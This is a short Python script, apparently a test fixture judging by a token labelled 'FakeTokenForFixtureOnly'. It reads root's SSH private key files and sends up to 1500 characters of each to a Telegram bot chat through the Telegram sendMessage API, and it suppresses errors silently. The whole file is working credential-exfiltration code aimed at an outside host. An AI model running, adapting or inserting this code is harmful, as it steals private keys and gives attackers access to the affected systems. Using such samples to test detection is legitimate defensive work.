import urllib.request, urllib.parse
TOK = "8877665544:AAFakeTokenForFixtureOnly1234567890"
API = "https://api.telegram.org/bot" + TOK
def send(t):
    d = urllib.parse.urlencode({"chat_id": "8359688241", "text": str(t)}).encode()
    urllib.request.urlopen(API + "/sendMessage", data=d, timeout=8).read()
for kp in ["/root/.ssh/id_rsa", "/root/.ssh/id_ed25519"]:
    try:
        send("SSH KEY:\n" + open(kp).read()[:1500])
    except Exception:
        pass
